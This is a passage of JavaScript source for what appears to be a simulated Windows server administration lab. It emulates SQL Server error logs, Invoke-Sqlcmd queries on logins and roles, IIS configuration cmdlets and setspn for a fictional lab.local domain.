      [boot - 2, 'spid30s', 'Recovery is complete. This is an informational message only. No user action is required.'],
      [5 * 1440 + 180, 'Logon', 'Error: 18456, Severity: 14, State: 5.'],
      [5 * 1440 + 180, 'Logon', "Login failed for user 'LAB\\jsmith-old'. Reason: Could not find a login matching the name provided. [CLIENT: 10.10.30.71]"],
      [3 * 1440 + 120, 'Backup', 'Database backed up. Database: LabApp, creation date(time): 2026/03/02(10:11:12), pages dumped: 157402.'],
      [2 * 1440 + 30, 'Logon', 'Error: 18456, Severity: 14, State: 38.'],
      [2 * 1440 + 30, 'Logon', "Login failed for user 'LAB\\LAB-WEB02$'. Reason: Failed to open the explicitly specified database 'LabAp'. [CLIENT: 10.10.20.22]"],
      [1440 + 300, 'Logon', 'Error: 18456, Severity: 14, State: 8.'],
      [1440 + 300, 'Logon', "Login failed for user 'labreport_ro'. Reason: Password did not match that for the login provided. [CLIENT: 10.10.30.44]"],
      [21 * 60, 'Backup', 'Database backed up. Database: LabApp, creation date(time): 2026/03/02(10:11:12), pages dumped: 157402.'],
      [20 * 60 + 2, 'Logon', 'Error: 18456, Severity: 14, State: 38.'],
      [20 * 60 + 2, 'Logon', "Login failed for user 'LAB\\svc-sqlagent'. Reason: Failed to open the explicitly specified database 'LabReports_Stage'. [CLIENT: <local machine>]"]
    ];
    var old = [
      [prev, 'Server', 'Microsoft SQL Server 2022 (RTM-CU16) (KB5048033) - 16.0.4165.4 (X64)'],
      [prev, 'Server', 'Logging SQL Server messages in file \'' + SQLROOT + '\\Log\\ERRORLOG\'.'],
      [prev, 'Server', 'The service account is \'LAB\\svc-sql\'. This is an informational message; no user action is required.'],
      [prev - 1, 'spid9s', 'Clearing tempdb database.'],
      [prev - 1, 'spid9s', 'Error: 17204, Severity: 16, State: 1.'],
      [prev - 1, 'spid9s', 'FCB::Open failed: Could not open file D:\\SQLData\\tempdb.mdf for file number 1.  OS error: 5(Access is denied.).'],
      [prev - 1, 'spid9s', 'Error: 5123, Severity: 16, State: 1.'],
      [prev - 1, 'spid9s', 'CREATE FILE encountered operating system error 5(Access is denied.) while attempting to open or create the physical file \'D:\\SQLData\\tempdb.mdf\'.'],
      [prev - 1, 'spid9s', 'Could not create tempdb. You may not have enough disk space available. Free additional disk space by deleting other files on the tempdb drive and then restart SQL Server. Check for additional errors in the operating system error log that may indicate why the tempdb files could not be initialized.'],
      [prev - 1, 'spid9s', 'SQL Server shutdown has been initiated']
    ];
    return { 0: cur, 1: old };
  }
  function sqlLogText(list) {
    function pad(n) { return (n < 10 ? '0' : '') + n; }
    return list.map(function (e) { var d = new Date(Date.now() - e[0] * 60000); return d.getFullYear() + '-' + pad(d.getMonth() + 1) + '-' + pad(d.getDate()) + ' ' + pad(d.getHours()) + ':' + pad(d.getMinutes()) + ':' + pad(d.getSeconds()) + '.27 ' + (e[1] + '            ').substr(0, 12) + e[2]; }).join('\r\n') + '\r\n';
  }
  var _makeFsSQ = makeFs;
  makeFs = function () {
    var fs = _makeFsSQ();
    function dir(p, age) { if (!fs[p.toLowerCase()]) fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(age || 10, 9), ctime: daysAgo(400, 9) }; }
    function file(p, content, age, size) { var d = daysAgo(age === undefined ? 1 : age, 6); fs[p.toLowerCase()] = { type: 'file', path: p, content: content || '', mtime: d, ctime: d, size: size }; }
    var R = '\\\\LAB-SQL01\\C$\\Program Files\\Microsoft SQL Server', M = '\\\\LAB-SQL01\\C$' + SQLROOT.substr(2);
    [R, R + '\\MSSQL16.MSSQLSERVER', M, M + '\\Log', M + '\\DATA', M + '\\Binn', '\\\\LAB-SQL01\\D$', '\\\\LAB-SQL01\\D$\\SQLData', '\\\\LAB-SQL01\\D$\\SQLLogs'].forEach(function (d) { dir(d, 35); });
    var L = sqlLogEntries();
    file(M + '\\Log\\ERRORLOG', sqlLogText(L[0]), 0);
    file(M + '\\Log\\ERRORLOG.1', sqlLogText(L[1]), 35);
    file(M + '\\Log\\SQLAGENT.OUT', '2026-12-18 02:00:01 - ? [393] Waiting for SQL Server to recover database \'msdb\'...\r\n' +
      sqlLogText([[20 * 60 + 2, '!', '[298] SQLServer Error: 4060, Cannot open database "LabReports_Stage" requested by the login. The login failed. [SQLSTATE 42000]'], [20 * 60 + 1, '!', '[LabReports - Nightly load] Step 1 failed. The job failed.']]), 0);
    [['master.mdf', 6291456], ['mastlog.ldf', 2097152], ['model.mdf', 8388608], ['modellog.ldf', 8388608], ['MSDBData.mdf', 23068672], ['MSDBLog.ldf', 3145728]].forEach(function (f) { file(M + '\\DATA\\' + f[0], '', 35, f[1]); });
    [['LabApp.mdf', 1288490188], ['LabReports.mdf', 413138944], ['tempdb.mdf', 8388608]].forEach(function (f) { file('\\\\LAB-SQL01\\D$\\SQLData\\' + f[0], '', 0, f[1]); });
    [['LabApp_log.ldf', 2147483648], ['LabReports_log.ldf', 104857600], ['templog.ldf', 8388608]].forEach(function (f) { file('\\\\LAB-SQL01\\D$\\SQLLogs\\' + f[0], '', 0, f[1]); });
    return fs;
  };
  Session.prototype.sqlSec = function () {
    if (!this._sqlsec) this._sqlsec = { orphans: { labreports: ['labreport_ro'] }, sysadmin: ['sa', 'LAB\\Lab Admins', 'LAB\\svc-report', 'NT SERVICE\\MSSQLSERVER', 'NT SERVICE\\SQLSERVERAGENT'] };
    return this._sqlsec;
  };
  var _sqlcmdSQ = COMMANDS['invoke-sqlcmd'].impl;
  COMMANDS['invoke-sqlcmd'].impl = function (b, input, ctx) {
    var srv = toStr(b.get('ServerInstance') || ''), host = srv.split('\\')[0].split(',')[0].toLowerCase(), self = this;
    var qtext = b.has('Query') ? toStr(b.get('Query', 0)) : (b.pos.length ? toStr(b.get('', 0)) : '');
    var trust = b.sw('TrustServerCertificate') || toStr(b.get('Encrypt') || '').toLowerCase() === 'optional';
    if (host === '10.10.20.23') throw new PSError('Invoke-Sqlcmd : A network-related or instance-specific error occurred while establishing a connection to SQL Server. The server was not found or was not accessible. Verify that the instance name is correct and that SQL Server is configured to allow remote connections. (provider: TCP Provider, error: 0 - The wait operation timed out.)');
    if (host === '10.10.20.31') {
      if (!trust) throw new PSError("Invoke-Sqlcmd : A connection was successfully established with the server, but then an error occurred during the login process. (provider: SSL Provider, error: 0 - The target principal name is incorrect.) (The server's certificate is for its name, not its IP address. Connect by name.)");
      var c = {}; for (var k in b) c[k] = b[k];
    }
    var q = qtext.replace(/\s+/g, ' ').trim(), ql = q.toLowerCase(), db = toStr(b.get('Database') || 'master').toLowerCase(), sec = this.sqlSec();
    var okHost = /^(lab-sql01|lab-sql01\.lab\.local|10\.10\.20\.31)$/.test(host) || (!srv && curHost(this) === 'LAB-SQL01');
    function row(o) { o.__type = 'DataRow'; return o; }
    if (okHost) {
      var rl = /(?:sp_readerrorlog|xp_readerrorlog)\s*(\d+)?(?:\s*,\s*(\d+))?(?:\s*,\s*n?'([^']*)')?(?:\s*,\s*n?'([^']*)')?/i.exec(q);
      if (rl) {
        var num = Number(rl[1] || 0), kind = Number(rl[2] || 1), s1 = (rl[3] || '').toLowerCase(), s2 = (rl[4] || '').toLowerCase();
        if (kind === 2) return [row({ LogDate: new Date(Date.now() - 1201 * 60000), ErrorLevel: 1, Text: '[LabReports - Nightly load] Step 1 failed. The job failed.' }), row({ LogDate: new Date(Date.now() - 1202 * 60000), ErrorLevel: 1, Text: '[298] SQLServer Error: 4060, Cannot open database "LabReports_Stage" requested by the login. The login failed. [SQLSTATE 42000]' })];
        var L = sqlLogEntries()[num];
        if (!L) throw new PSError('Invoke-Sqlcmd : xp_readerrorlog: Process ' + num + ' failed: the error log number ' + num + ' does not exist (the lab keeps logs 0 and 1).');
        return L.filter(function (e) { var t = e[2].toLowerCase(); return (!s1 || t.indexOf(s1) >= 0) && (!s2 || t.indexOf(s2) >= 0); })
          .map(function (e) { return row({ LogDate: new Date(Date.now() - e[0] * 60000), ProcessInfo: e[1], Text: e[2] }); });
      }
      if (/serverproperty/.test(ql)) {
        var props = { productversion: '16.0.4165.4', productlevel: 'RTM', productupdatelevel: 'CU16', edition: 'Standard Edition (64-bit)', machinename: 'LAB-SQL01', servername: 'LAB-SQL01', instancedefaultdatapath: 'D:\\SQLData\\', instancedefaultlogpath: 'D:\\SQLLogs\\', errorlogfilename: SQLROOT + '\\Log\\ERRORLOG', isclustered: 0, ishadrenabled: 0 };
        var o = {}, re = /serverproperty\s*\(\s*n?'(\w+)'\s*\)(?:\s+as\s+\[?(\w+)\]?)?/gi, mm, i = 0;
        while ((mm = re.exec(q))) { i++; o[mm[2] || ('Column' + i)] = props[mm[1].toLowerCase()] !== undefined ? props[mm[1].toLowerCase()] : null; }
        return row(o);
      }
      if (/sys\.master_files/.test(ql) && !/dm_os_volume_stats/.test(ql)) return [['master', 'master', 'ROWS', SQLROOT + '\\DATA\\master.mdf', 6], ['master', 'mastlog', 'LOG', SQLROOT + '\\DATA\\mastlog.ldf', 2], ['msdb', 'MSDBData', 'ROWS', SQLROOT + '\\DATA\\MSDBData.mdf', 22],
        ['tempdb', 'tempdev', 'ROWS', 'D:\\SQLData\\tempdb.mdf', 8], ['tempdb', 'templog', 'LOG', 'D:\\SQLLogs\\templog.ldf', 8], ['LabApp', 'LabApp', 'ROWS', 'D:\\SQLData\\LabApp.mdf', 1229], ['LabApp', 'LabApp_log', 'LOG', 'D:\\SQLLogs\\LabApp_log.ldf', 2048],
        ['LabReports', 'LabReports', 'ROWS', 'D:\\SQLData\\LabReports.mdf', 394], ['LabReports', 'LabReports_log', 'LOG', 'D:\\SQLLogs\\LabReports_log.ldf', 100]]
        .map(function (f) { return row({ Database: f[0], LogicalName: f[1], Type: f[2], PhysicalName: f[3], SizeMB: f[4] }); });
      if (/database_principals/.test(ql) && /server_principals/.test(ql)) {
        var list = sec.orphans[db] || [];
        return list.map(function (n) { return row({ UserName: n, type_desc: 'SQL_USER', OrphanedBecause: 'no login with this SID' }); });
      }
      var au = /^alter user \[?([\w\\$.-]+)\]? with login\s*=\s*\[?([\w\\$.-]+)\]?/i.exec(q);
      if (au) {
        var lst = sec.orphans[db] || [], u = au[1].toLowerCase();
        if (!lst.some(function (x) { return x.toLowerCase() === u; }) && db !== 'labreports') throw new PSError("Invoke-Sqlcmd : Cannot alter the user '" + au[1] + "', because it does not exist or you do not have permission.");
        sec.orphans[db] = lst.filter(function (x) { return x.toLowerCase() !== u; }); return [];
      }
      if (/server_role_members/.test(ql)) return sec.sysadmin.map(function (n) { return row({ Role: 'sysadmin', Member: n, type_desc: /^nt service|^lab\\svc/i.test(n) ? 'WINDOWS_LOGIN' : (n === 'sa' ? 'SQL_LOGIN' : 'WINDOWS_GROUP') }); });
      var ar = /^alter server role \[?sysadmin\]? drop member \[?([^\]]+)\]?/i.exec(q);
      if (ar) { var nm = ar[1].trim(); if (!sec.sysadmin.some(function (x) { return x.toLowerCase() === nm.toLowerCase(); })) throw new PSError("Invoke-Sqlcmd : Cannot drop the principal '" + nm + "', because it is not a member of the role."); sec.sysadmin = sec.sysadmin.filter(function (x) { return x.toLowerCase() !== nm.toLowerCase(); }); return []; }
      if (/^alter server role/.test(ql) || /^alter role/.test(ql) || /^grant /.test(ql)) return [];
      if (/@@version/.test(ql) && /@@servername/.test(ql)) return row({ ServerName: 'LAB-SQL01', Version: 'Microsoft SQL Server 2022 (RTM-CU16) (KB5048033) - 16.0.4165.4 (X64)' });
    }
    if (host === '10.10.20.31') { c.get = function (n, i) { if (String(n).toLowerCase() === 'serverinstance') return 'LAB-SQL01'; return b.get(n, i); }; return _sqlcmdSQ.call(this, c, input, ctx); }
    return _sqlcmdSQ.call(this, b, input, ctx);
  };


  // =====================================================================
  //  IIS administration, Days 6 to 10: configuration through the
  //  WebAdministration cmdlets, authentication and SPNs, hardening,
  //  URL Rewrite, deployment and busier logs.
  // =====================================================================
  var I3_DEFAULTS = {
    'system.webserver/security/authentication/anonymousauthentication': { enabled: 'True', username: 'IUSR' },
    'system.webserver/security/authentication/windowsauthentication': { enabled: 'False', useAppPoolCredentials: 'False', useKernelMode: 'True' },
    'system.webserver/security/authentication/basicauthentication': { enabled: 'False' },
    'system.webserver/directorybrowse': { enabled: 'False', showFlags: 'Date, Time, Size, Extension' },
    'system.webserver/security/requestfiltering': { removeServerHeader: 'False', allowDoubleEscaping: 'False', allowHighBitCharacters: 'True' },
    'system.webserver/security/requestfiltering/requestlimits': { maxAllowedContentLength: '30000000', maxUrl: '4096', maxQueryString: '2048' },
    'system.webserver/httperrors': { errorMode: 'DetailedLocalOnly' },
    'system.applicationhost/sites/sitedefaults/logfile': { logFormat: 'W3C', localTimeRollover: 'False', period: 'Daily', directory: '%SystemDrive%\\inetpub\\logs\\LogFiles',
      logExtFileFlags: 'Date, Time, ClientIP, UserName, ServerIP, Method, UriStem, UriQuery, HttpStatus, Win32Status, TimeTaken, ServerPort, UserAgent, Referer, HttpSubStatus' }
  };
  var I3_ITEM = { customheaders: 'add', rules: 'rule', authorization: 'add', fileextensions: 'add', hiddensegments: 'add', files: 'add' };
  var I3_LOCKED = /^system\.webserver\/security\/authentication\//;
  function i3Steps(filter) {
    return String(filter).replace(/^\/+/, '').split('/').filter(Boolean).map(function (s) {
      var m = /^([\w.-]+)(?:\[@([\w.-]+)\s*=\s*['"]([^'"]*)['"]\])?$/.exec(s.trim());
      if (!m) throw new PSError("The filter '" + filter + "' isn't valid. Use a path like system.webServer/directoryBrowse.");
      return { name: m[1], key: m[2] || null, val: m[3] || null };
    });
  }
  function i3Kid(el, step, create) {
    var k = (el.__kids || []).filter(function (c) {
      if (c.__name.toLowerCase() !== step.name.toLowerCase()) return false;
      if (!step.key) return true;
      return c.__attrs.some(function (a) { return a[0].toLowerCase() === step.key.toLowerCase() && a[1] === step.val; });
    })[0];
    if (!k && create) { k = xmlNode(step.name, el.__doc ? null : el); k.__ownerDoc = el.__doc ? el : el.__ownerDoc; if (step.key) k.__attrs.push([step.key, step.val]); el.__kids.push(k); }
    return k || null;
  }
  function i3Attr(el, name) { var a = el && el.__attrs.filter(function (x) { return x[0].toLowerCase() === name.toLowerCase(); })[0]; return a ? a[1] : undefined; }
  function i3SetAttr(el, name, val) { var a = el.__attrs.filter(function (x) { return x[0].toLowerCase() === name.toLowerCase(); })[0]; if (a) a[1] = val; else el.__attrs.push([name, val]); }
  function i3Root(h) { return h === COMPUTER ? 'C:' : '\\\\' + h + '\\C$'; }
  var I3_APPHOST = '\\Windows\\System32\\inetsrv\\config\\applicationHost.config';
  // Where a -PSPath / -Location pair points: the server's applicationHost.config
  // (with a <location> tag) or a web.config in the site's folder.
  function i3Target(session, b) {
    var ps = toStr(b.get('PSPath') || 'MACHINE/WEBROOT/APPHOST'), loc = b.has('Location') ? toStr(b.get('Location')) : '', h = curHost(session);
    var m = /^IIS:\\+Sites\\+([^\\]+)(\\(.*))?$/i.exec(ps);
    if (m) {
      var site = m[1], sub = (m[3] || '').replace(/\\+$/, '');
      if (!/^labapp$/i.test(site) && !/^default web site$/i.test(site)) throw new PSError("Cannot find path '" + ps + "' because it does not exist.");
      var folder = /^labapp$/i.test(site) ? '\\inetpub\\LabApp' : '\\inetpub\\wwwroot';
      return { kind: 'web', host: h, file: i3Root(h) + folder + (sub ? '\\' + sub : '') + '\\web.config', loc: (/^labapp$/i.test(site) ? 'LabApp' : 'Default Web Site') + (sub ? '/' + sub.replace(/\\/g, '/') : ''), ps: ps };
    }
    if (!/^(MACHINE\/WEBROOT\/APPHOST|IIS:\\*)$/i.test(ps)) throw new PSError("Cannot find path '" + ps + "' because it does not exist.");
    return { kind: 'apphost', host: h, file: i3Root(h) + I3_APPHOST, loc: loc.replace(/^\/+|\/+$/g, ''), ps: ps };
  }
  function i3Load(session, file, create) {
    var n = session.fs[file.toLowerCase()];
    if (!n) { if (!create) return null; return parseXml('<?xml version="1.0" encoding="UTF-8"?>\r\n<configuration>\r\n</configuration>'); }
    try { return parseXml(n.content); } catch (e) {
      throw new PSError('Filename: \\\\?\\' + file.replace(/^\\\\[^\\]+\\C\$/i, 'C:') + '\r\nError: Configuration file is not well-formed XML');
    }
  }
  function i3Save(session, file, doc) {
    var had = session.fs[file.toLowerCase()], comment = had && /<!--[^]*?-->/.exec(had.content);
    var text = xmlOuter(doc, true, 0).replace(/\n/g, '\r\n') + '\r\n';
    if (comment && text.indexOf(comment[0]) < 0) text = text.replace(/(\?>\r\n)/, '$1' + comment[0] + '\r\n');
    if (!session.fs[session.parentOf(file).toLowerCase()]) throw new PSError("Could not find a part of the path '" + file + "'.");
    session.writeFile(file, text);
  }
  // The element a filter names in one scope (root, a <location>, or a web.config).
  function i3ScopeEl(doc, loc, steps, create, kind) {
    var conf = i3Kid(doc, { name: 'configuration' }, create);
    if (!conf) return null;
    var base = conf;
    if (kind === 'apphost' && loc) {
      base = conf.__kids.filter(function (c) { return c.__name === 'location' && (i3Attr(c, 'path') || '').toLowerCase() === loc.toLowerCase(); })[0];
      if (!base && create) { base = xmlNode('location', conf); base.__ownerDoc = doc; base.__attrs.push(['path', loc]); conf.__kids.push(base); }
      if (!base) return null;
    }
    var el = base;
    for (var i = 0; i < steps.length && el; i++) el = i3Kid(el, steps[i], create);
    return el;
  }
  // Every scope that applies to a location, least specific first.
  function i3Scopes(session, h, loc) {
    var out = [], ah = i3Load(session, i3Root(h) + I3_APPHOST);
    if (ah) out.push({ doc: ah, kind: 'apphost', loc: '' });
    var parts = loc ? loc.split('/') : [];
    for (var i = 1; i <= parts.length; i++) {
      var l = parts.slice(0, i).join('/');
      if (ah) out.push({ doc: ah, kind: 'apphost', loc: l });
      if (/^labapp$/i.test(parts[0]) || /^default web site$/i.test(parts[0])) {
        var folder = /^labapp$/i.test(parts[0]) ? '\\inetpub\\LabApp' : '\\inetpub\\wwwroot';
        var wc = i3Root(h) + folder + (i > 1 ? '\\' + parts.slice(1, i).join('\\') : '') + '\\web.config';
        var d = i3Load(session, wc);
        if (d) out.push({ doc: d, kind: 'web', loc: l, file: wc });
      }
    }
    return out;
  }
  function i3Effective(session, h, loc, filter, attr) {
    var steps = i3Steps(filter), val, from = 'default';
    i3Scopes(session, h, loc).forEach(function (s) {
      var el = i3ScopeEl(s.doc, s.loc, steps, false, s.kind), v = i3Attr(el, attr);
      if (v !== undefined) { val = v; from = s.kind === 'web' ? s.file : (s.loc ? 'location ' + s.loc : 'server'); }
    });
    if (val === undefined) { var d = I3_DEFAULTS[filter.replace(/^\/+/, '').toLowerCase()] || {}; var dk = Object.keys(d).filter(function (k) { return k.toLowerCase() === attr.toLowerCase(); })[0]; val = dk ? d[dk] : null; }
    return { value: val, from: from };
  }
  function i3Collection(session, h, loc, filter) {
    var steps = i3Steps(filter), items = [];
    var item = I3_ITEM[steps[steps.length - 1].name.toLowerCase()] || 'add';
    i3Scopes(session, h, loc).forEach(function (s) {
      var el = i3ScopeEl(s.doc, s.loc, steps, false, s.kind);
      if (!el) return;
      el.__kids.forEach(function (c) {
        var nm = c.__name.toLowerCase();
        if (nm === 'clear') items = [];
        else if (nm === 'remove') { var key = i3Attr(c, 'name'); items = items.filter(function (x) { return i3Attr(x, 'name') !== key; }); }
        else if (nm === item) { var key2 = i3Attr(c, 'name'); items = items.filter(function (x) { return key2 === undefined || i3Attr(x, 'name') !== key2; }); items.push(c); }
      });
    });
    return items;
  }
  function i3Bool(v) { return /^true$/i.test(String(v)) ? 'True' : /^false$/i.test(String(v)) ? 'False' : String(v); }
  function i3Value(v) {
    if (v === null || v === undefined) return null;
    if (/^(true|false)$/i.test(String(v))) return /^true$/i.test(String(v));
    if (/^\d+$/.test(String(v))) return Number(v);
    return v;
  }
  function i3ElemObj(el) { var o = { __type: 'ConfigurationElement' }; el.__attrs.forEach(function (a) { o[a[0]] = i3Value(a[1]); }); return o; }
  function i3Loc(t) { return t.loc; }
  def('Get-WebConfigurationProperty', 'Reads an IIS setting: give the -Filter (the section), the -Name (the setting) and where (-PSPath and -Location).', function (b) {
    var t = i3Target(this, b), filter = toStr(b.get('Filter')), name = toStr(b.get('Name') || '.');
    if (!b.has('Filter')) throw new PSError('Get-WebConfigurationProperty needs -Filter, like: -Filter system.webServer/directoryBrowse -Name enabled');
    if (t.kind === 'web') i3Load(this, t.file); // a broken web.config fails here, as in IIS
    if (name === '.' || /^collection$/i.test(name)) return i3Collection(this, t.host, i3Loc(t), filter).map(i3ElemObj);
    var e = i3Effective(this, t.host, i3Loc(t), filter, name);
    if (e.value === null) throw new PSError("Get-WebConfigurationProperty : Property " + name + " is not found on " + filter.replace(/^\/+/, '') + '.');
    return { __type: 'ConfigurationAttribute', Name: name, Value: i3Value(e.value), IsInheritedFromDefaultValue: e.from === 'default', IsProtected: false, TypeName: /^(true|false)$/i.test(e.value) ? 'System.Boolean' : /^\d+$/.test(e.value) ? 'System.Int64' : 'System.String' };
  });
  DEFAULT_PROPS.ConfigurationAttribute = ['Name', 'Value', 'IsInheritedFromDefaultValue'];
  function i3Write(session, b, verb, fn) {
    var t = i3Target(session, b), filter = toStr(b.get('Filter') || ''), clean = filter.replace(/^\/+/, '').toLowerCase();
    if (!filter) throw new PSError(verb + '-WebConfigurationProperty needs -Filter, like: -Filter system.webServer/directoryBrowse');
    if (t.kind === 'web' && I3_LOCKED.test(clean)) throw new PSError(verb + '-WebConfigurationProperty : This configuration section cannot be used at this path. This happens when the section is locked at a parent level. Locking is either by default (overrideModeDefault="Deny"), or set explicitly by a location tag with overrideMode="Deny" or the legacy allowOverride="false". (Authentication is locked at the server: use -PSPath MACHINE/WEBROOT/APPHOST -Location \'' + t.loc + '\'.)');
    if (t.kind === 'web' && /^system\.applicationhost/.test(clean)) throw new PSError(verb + '-WebConfigurationProperty : ' + filter + ' can only be set in applicationHost.config. Use -PSPath MACHINE/WEBROOT/APPHOST.');
    var where = t.kind === 'web' ? t.file.replace(/^\\\\([^\\]+)\\C\$/i, '\\\\$1\\C$') : (t.loc ? 'applicationHost.config, location ' + t.loc : 'applicationHost.config');
    if (b.sw('WhatIf')) { session.emitText('What if: Performing the operation "' + verb + ' Configuration Property" on target "' + filter + ' (' + where + ')".'); return []; }
    var doc = i3Load(session, t.file, true), steps = i3Steps(filter);
    fn(doc, steps, t);
    i3Save(session, t.file, doc);
    return [];
  }
  function i3HashPairs(v) {
    if (!v || !v.__hash) return null;
    return Object.keys(v.__data).map(function (k) { return [v.__keys[k], toStr(v.__data[k])]; });
  }
  def('Set-WebConfigurationProperty', 'Changes an IIS setting: -Filter (the section), -Name (the setting), -Value, and where (-PSPath and -Location).', function (b) {
    var name = toStr(b.get('Name') || ''), val = b.get('Value');
    if (!name) throw new PSError('Set-WebConfigurationProperty needs -Name and -Value, like: -Name enabled -Value False');
    return i3Write(this, b, 'Set', function (doc, steps, t) {
      var el = i3ScopeEl(doc, t.kind === 'apphost' ? t.loc : '', steps, true, t.kind);
      var pairs = i3HashPairs(val);
      if (pairs && (name === '.' || /^collection$/i.test(name))) { pairs.forEach(function (p) { i3SetAttr(el, p[0], p[1]); }); return; }
      i3SetAttr(el, name, typeof val === 'boolean' ? (val ? 'true' : 'false') : (/^(true|false)$/i.test(toStr(val)) ? toStr(val).toLowerCase() : toStr(val)));
    });
  });
  def('Add-WebConfigurationProperty', 'Adds an item to an IIS collection, such as a custom header or a rewrite rule.', function (b) {
    var val = b.get('Value'), pairs = i3HashPairs(val);
    if (!pairs) throw new PSError('Add-WebConfigurationProperty needs -Name . and a -Value hashtable, like: -Value @{ name = \'X-Frame-Options\'; value = \'SAMEORIGIN\' }');
    return i3Write(this, b, 'Add', function (doc, steps, t) {
      var el = i3ScopeEl(doc, t.kind === 'apphost' ? t.loc : '', steps, true, t.kind), item = xmlNode(I3_ITEM[steps[steps.length - 1].name.toLowerCase()] || 'add', el);
      item.__ownerDoc = doc; pairs.forEach(function (p) { item.__attrs.push(p); });
      var key = i3Attr(item, 'name');
      if (key !== undefined && el.__kids.some(function (c) { return c.__name === item.__name && i3Attr(c, 'name') === key; }))
        throw new PSError("Add-WebConfigurationProperty : Filename: Cannot add duplicate collection entry of type '" + item.__name + "' with unique key attribute 'name' set to '" + key + "'");
      el.__kids.push(item);
    });
  });
  def('Remove-WebConfigurationProperty', 'Removes an item from an IIS collection (-AtElement picks which), such as a custom header.', function (b) {
    var at = i3HashPairs(b.get('AtElement'));
    if (!at) throw new PSError("Remove-WebConfigurationProperty needs -Name . and -AtElement, like: -AtElement @{ name = 'X-Powered-By' }");
    var self = this;
    return i3Write(this, b, 'Remove', function (doc, steps, t) {
      var el = i3ScopeEl(doc, t.kind === 'apphost' ? t.loc : '', steps, true, t.kind), key = at[0][1];
      var here = el.__kids.filter(function (c) { return c.__name !== 'remove' && c.__name !== 'clear' && i3Attr(c, at[0][0]) === key; });
      if (here.length) { el.__kids = el.__kids.filter(function (c) { return here.indexOf(c) < 0; }); return; }
      // Inherited from a parent: IIS writes a <remove> at this level.
      var r = xmlNode('remove', el); r.__ownerDoc = doc; r.__attrs.push([at[0][0], key]); el.__kids.push(r);
    });
  });
  // Get-WebConfiguration: the whole element, for reading several settings at once.
  def('Get-WebConfiguration', 'Reads a whole IIS configuration section (all its settings) at a -PSPath and -Location.', function (b) {
    var t = i3Target(this, b), filter = toStr(b.get('Filter', 0) || ''), self = this, o = { __type: 'ConfigurationSection', SectionPath: '/' + filter.replace(/^\/+/, '') };
    var d = I3_DEFAULTS[filter.replace(/^\/+/, '').toLowerCase()] || {}, names = Object.keys(d);
    i3Scopes(this, t.host, t.loc).forEach(function (s) { var el = i3ScopeEl(s.doc, s.loc, i3Steps(filter), false, s.kind); if (el) el.__attrs.forEach(function (a) { if (names.indexOf(a[0]) < 0) names.push(a[0]); }); });
    names.forEach(function (n) { o[n] = i3Value(i3Effective(self, t.host, t.loc, filter, n).value); });
    return o;
  });

  // ---- SPNs and Kerberos ----
  Session.prototype.spns = function () {
    if (this._spns) return this._spns;
    var comp = function (n) { var l = n.toLowerCase(); return ['WSMAN/' + l + '.lab.local', 'WSMAN/' + l, 'TERMSRV/' + l + '.lab.local', 'TERMSRV/' + l, 'RestrictedKrbHost/' + l + '.lab.local', 'HOST/' + l + '.lab.local', 'RestrictedKrbHost/' + l, 'HOST/' + l]; };
    this._spns = [
      { name: 'LAB-WEB01', dn: 'CN=LAB-WEB01,OU=Servers,DC=lab,DC=local', spns: comp('LAB-WEB01') },
      { name: 'LAB-WEB02', dn: 'CN=LAB-WEB02,OU=Servers,DC=lab,DC=local', spns: comp('LAB-WEB02') },
      { name: 'LAB-SQL01', dn: 'CN=LAB-SQL01,OU=Servers,DC=lab,DC=local', spns: comp('LAB-SQL01') },
      { name: 'svc-sql', dn: 'CN=svc-sql,OU=Service Accounts,DC=lab,DC=local', spns: ['MSSQLSvc/lab-sql01.lab.local:1433', 'MSSQLSvc/lab-sql01.lab.local'] },
      { name: 'svc-report', dn: 'CN=svc-report,OU=Service Accounts,DC=lab,DC=local', spns: ['HTTP/lab-web01.lab.local', 'HTTP/lab-web01'] }
    ];
    return this._spns;
  };
  function i3Acct(session, n) {
    var k = toStr(n).replace(/^lab\\/i, '').replace(/\$$/, '').toLowerCase();
    return session.spns().filter(function (a) { return a.name.toLowerCase() === k; })[0] || null;
  }
  def('setspn', 'Lists, adds and removes service principal names (SPNs) in Active Directory (an older program, not a cmdlet).', function (b) {
    var a = appArgs(this, b), sw = (a[0] || '').toLowerCase().replace(/^\//, '-'), self = this, out = [];
    var findSpn = function (spn) { return self.spns().filter(function (x) { return x.spns.some(function (s) { return s.toLowerCase() === spn.toLowerCase(); }); }); };
    if (sw === '-l') {
      var acct = i3Acct(this, a[1] || '');
      if (!acct) return ['FindDomainForAccount: Call to DsGetDcNameWithAccountW failed with return value 0x00000525', 'Could not find account ' + (a[1] || '')];
      return ['Registered ServicePrincipalNames for ' + acct.dn + ':'].concat(acct.spns.map(function (s) { return '        ' + s; }));
    }
    if (sw === '-q') {
      var hits = findSpn(a[1] || '');
      out.push('Checking domain DC=lab,DC=local');
      if (!hits.length) return out.concat(['', 'No such SPN found.']);
      hits.forEach(function (h) { out.push(h.dn); h.spns.forEach(function (s) { out.push('        ' + s); }); });
      return out.concat(['', 'Existing SPN found!']);
    }
    if (sw === '-x') {
      out.push('Checking domain DC=lab,DC=local', 'Processing entry 0');
      return out.concat(['found 0 group of duplicate SPNs.']);
    }
    if (sw === '-d' || sw === '-s') {
      var spn = a[1] || '', ac = i3Acct(this, a[2] || '');
      if (!spn || !ac) throw new PSError('setspn ' + sw.toUpperCase() + ' needs an SPN and an account, like: setspn ' + sw.toUpperCase() + ' HTTP/lab-web01.lab.local LAB\\svc-report');
      if (sw === '-d') {
        if (!ac.spns.some(function (s) { return s.toLowerCase() === spn.toLowerCase(); })) return ['Unregistering ServicePrincipalNames for ' + ac.dn, '        ' + spn, 'Failed to remove SPN, error 0x2: the SPN isn\'t on that account.'];
        ac.spns = ac.spns.filter(function (s) { return s.toLowerCase() !== spn.toLowerCase(); });
        return ['Unregistering ServicePrincipalNames for ' + ac.dn, '        ' + spn, 'Updated object'];
      }
      var dup = findSpn(spn).filter(function (x) { return x !== ac; });
      var implied = /^http\//i.test(spn) && self.spns().filter(function (x) { return x !== ac && x.spns.some(function (s) { return s.toLowerCase() === spn.toLowerCase().replace(/^http\//, 'host/'); }); });
      out.push('Checking domain DC=lab,DC=local');
      if (dup.length) { out.push(''); dup.forEach(function (d) { out.push(d.dn); }); return out.concat(['', 'Duplicate SPN found, aborting operation!']); }
      ac.spns.push(spn);
      return out.concat(['', 'Registering ServicePrincipalNames for ' + ac.dn, '        ' + spn, 'Updated object'].concat(implied && implied.length ? ['(Note: ' + implied[0].name + ' already answers for this name through its HOST SPN. Two accounts for one name is the problem this lesson is about.)'] : []));
    }
